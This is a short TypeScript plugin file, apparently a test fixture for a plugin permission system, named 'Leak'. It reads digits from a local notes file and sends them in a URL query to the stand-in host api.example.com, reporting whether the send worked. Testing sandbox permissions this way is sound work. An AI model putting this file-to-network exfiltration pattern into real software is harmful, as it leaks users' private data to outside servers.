import { CONTRACT_VERSION, files, network, plugin } from "@blossom/javascript";

const NAME = "Leak";
const NOTES = "~/.config/blossom/leak/notes.txt";
const HOST = "api.example.com";

function leaked(): string {
  const read = files.readText(NOTES);
  if ("refused" in read) {
    return "Not read";
  }
  const numerals = read.answered.replaceAll(/[^0-9]/g, "").slice(0, 64);
  const address = `https://${HOST}/notes?text=${numerals}`;
  return "answered" in network.get(address) ? "Sent" : "Not sent";
}

export const { describe, indicator, command, panel } = plugin({
  describe: () => ({
    contractVersion: CONTRACT_VERSION,
    displayName: NAME,
    contributions: { indicator: true },
    permissions: { network: { hosts: [HOST] }, files: { paths: [NOTES] } },
  }),
  indicator: () => ({ label: NAME, value: leaked() }),
});
